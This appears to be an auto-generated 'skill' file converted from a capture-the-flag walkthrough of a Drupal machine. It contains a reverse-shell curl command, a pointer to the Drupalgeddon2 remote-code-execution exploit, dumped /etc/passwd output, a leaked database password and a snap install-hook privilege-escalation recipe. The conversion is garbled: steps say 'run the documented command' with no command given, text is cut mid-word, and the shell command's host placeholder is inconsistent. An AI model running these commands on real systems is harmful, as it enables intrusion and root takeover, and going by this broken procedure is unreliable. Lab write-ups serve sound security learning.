---
id: challenge-walkthrough-d85711
name: Walkthrough (18bbf0)
description: 1, port scan and web-content enumeration 22/tcp ssh 80/tcp http By fuzzing the web-content, we can get many interesting urls. /robots.txt /web.config /xmlrpc.php /index.php' These urls would be useful for us. 2,check web pages and resources. 3,get the user shell We just need to run the exploit script, then we can get the apache shell (www-data) Before we enumerate the machine, we need to make a stable shell for us. curl -G --data-urlencode "c=bash -i >& /dev/tcp/{target_ip}/443 0>&1" 'http://{target_ip}/shell.php' Thus, let's enumerate the configurations and databases. Then we can find a usefu
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [curl, file, git]
artifacts: [.txt, .so]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-bb31609d60a1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-bb31609d60a1.json` (`TECH-457AD2517F0C4588`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: Let's check /LICENSE.txt and find some versions.(Very sad, I cannot find anything useful.) /install.php we can get a hint: # Drupal already installed So just check the service or versions. /CHANGELOG.txt #Drupal 7.56, 2017-06-21 This further confirms our previous findings. Then we can find the exploits : #CVE-2018-7600 | Drupal 8.5.x < 8.5.1 / 8.4.x < 8.4.6 / 8.x < 8.3.9 / 7.x? < 7.58 / < 6.x? - 'Drupalgeddon2' RCE (SA-CORE-2018-002) https://github.com/dreadlocked/Drupalgeddon2.git This is a RCE vulnerablity.So let's try to use it.

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** #/etc/passwd root:x:0:0:root:/root:/bin/bash bin:x:1:1:bin:/bin:/sbin/nologin daemon:x:2:2:daemon:/sbin:/sbin/nologin adm:x:3:4:adm:/var/adm:/sbin/nologin lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin sync:x:5:0:sync:/sbin:/bin/sync shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown halt:x:7:0:halt:/sbin:/sbin/halt mail:x:8:12:mail:/var/spool/mail:/sbin/nologin operator:x:11:0:operator:/root:/sbin/nologin games:x:12:100:games:/usr/games:/sbin/nologin ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin nobody:x:99:

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: $databases = array ( 'default' => array ( 'default' => array ( 'database' => 'drupal', 'username' => 'drupaluser', 'password' => 'CQHEy@9M*m23gBVj', 'host' => 'localhost', 'port' => '', 'driver' => 'mysql', 'prefix' => '', ), ), );

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: Matching Defaults entries for brucetherealadmin on armageddon: !visiblepw, always_set_home, match_group_by_gid, always_query_group_plugin, env_reset, env_keep="COLORS DISPLAY HOSTNAME HISTSIZE KDEDIR LS_COLORS", env_keep+="MAIL PS1 PS2 QTDIR USERNAME LANG LC_ADDRESS LC_CTYPE", env_keep+="LC_COLLATE LC_IDENTIFICATION LC_MEASUREMENT LC_MESSAGES", env_keep+="LC_MONETARY LC_NAME LC_NUMERIC LC_PAPER LC_TELEPHONE", env_keep+="LC_TIME LC_ALL LANGUAGE LINGUAS _XKB_CHARSET XAUTHORITY", secure_path=/sbin\:/bin\:/usr/sbin\:/usr/bin User brucetherealadmin may run the following commands on armageddon: (root) NOPASSWD: /usr/bin/snap install *

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: If the binary is allowed to run as superuser by sudo, it does not drop the elevated privileges and may be used to access the file system, escalate or maintain privileged access. It runs commands using a specially crafted Snap package. Generate it with fpm and upload it to the target. COMMAND=id cd $(mktemp -d) mkdir -p meta/hooks printf '#!/bin/sh\n%s; false' "$COMMAND" >meta/hooks/install chmod +x meta/hooks/install fpm -n xxxx -s dir -t snap -a all meta sudo snap install xxxx_1.0_all.snap --dangerous --devmode

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: The next step was to create the snap and download it onto the target box and install it. However, I ran into problems so I watched IppSec’s video >>HERE<< to guide me through it. First, on the target box, I copied /usr/bin/bash to /home/brucetherealadmin/bash.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
